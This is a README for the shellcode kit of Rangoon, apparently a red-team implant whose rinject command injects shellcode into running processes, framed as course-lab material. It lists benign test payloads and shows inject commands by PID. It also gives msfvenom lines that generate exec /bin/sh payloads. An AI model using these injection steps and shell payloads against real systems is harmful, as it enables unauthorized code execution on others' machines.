# Rangoon shellcode kit

Small custom-asm test shellcodes for the `rinject` command. For real
payloads use msfvenom (external tool) or your own asm — Rangoon, like
Poseidon, injects operator-supplied shellcode; it does not generate it.

## Files

| File | Bytes | Effect |
|---|---|---|
| `mac-arm64/ret.bin` | 4 | returns immediately (cleanest first test) |
| `mac-arm64/exit42.bin` | 12 | target exits with status 42 (`echo $?`) |
| `mac-arm64/hello.bin` | 52 | writes `rangoon-injected` to target stdout, then exit(0) |
| `linux-arm64/ret.bin` | 4 | returns; hijacked thread resumes normally |
| `linux-arm64/exit42.bin` | 12 | target exits with status 42 |
| `linux-amd64/ret.bin` | 1 | returns; hijacked thread resumes normally |
| `linux-amd64/exit42.bin` | 12 | target exits with status 42 |

`.S` sources are next to each `.bin`. Rebuild any of them with:

```sh
./build.sh mac-arm64/hello.S
```

`build.sh` assembles with clang and extracts the code section to a flat
binary. It handles the host difference itself (macOS `otool`, Linux
`objdump`), including otool's big-endian dword groups on arm64. Linux
targets can also be assembled on the Mac — instructions are
OS-independent; only the syscall numbers differ per OS.

## Using with rinject

```text
# file flow: upload to the target first, then inject
upload shellcode/mac-arm64/exit42.bin /tmp/sc.bin
rinject 1234 /tmp/sc.bin

# tiny tests need no file at all
rinject 1234 hex:c0035fd6        # arm64 ret
rinject 1234 hex:c3              # amd64 ret
```

The shellcode architecture must match the target process — `rinject`
refuses mismatches before writing anything to the target. Output is
quiet on success; only errors are reported.

## msfvenom examples (external)

```sh
msfvenom -p linux/aarch64/exec CMD=/bin/sh -f raw -o sc.bin
msfvenom -p linux/x64/exec CMD=/bin/sh    -f raw -o sc.bin
msfvenom -p osx/aarch64/exec CMD=/bin/sh  -f raw -o sc.bin   # check availability: msfvenom -l payloads | grep -E 'aarch64|x64/exec'
```

Treat msfvenom output like any other shellcode: `upload` it, then
`rinject <pid> <file>`.

## Lab safety

Inject only into processes you spawned in the course lab
(`exit42`/`hello` kill the target). See `docs/RINJECT_NOTES.md` for the
full flow, macOS signing constraints, and verification steps.
